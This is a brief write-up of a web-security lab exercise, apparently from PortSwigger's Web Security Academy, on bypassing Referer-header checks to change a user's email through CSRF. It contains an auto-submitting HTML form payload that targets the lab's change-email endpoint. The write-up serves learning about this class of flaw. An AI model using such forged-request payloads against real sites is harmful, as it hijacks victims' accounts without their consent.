First, the requests were intercepted and checked.
![alt text](image.png)

I tried to replace the header "Referer" to other value and change the source, the result was "Invalid referer header".
![alt text](image-1.png)

The I tried to redirect the user with the malicious html form but the result was the same, "Invalid referer header:
```
<meta name="referrer" content="never">
<form action="https://0a20003403cef60a80f71ce20053001e.web-security-academy.net/my-account/change-email" method="post">
    <input type="hidden" name="email" value="hi1@gmail.com"/>
</form>
<script>
    document.forms[0].submit()
</script>
```

So, I moved to the header section where I manually insert new, working referer link which was used by the user and changed email is the result.

![alt text](image-2.png)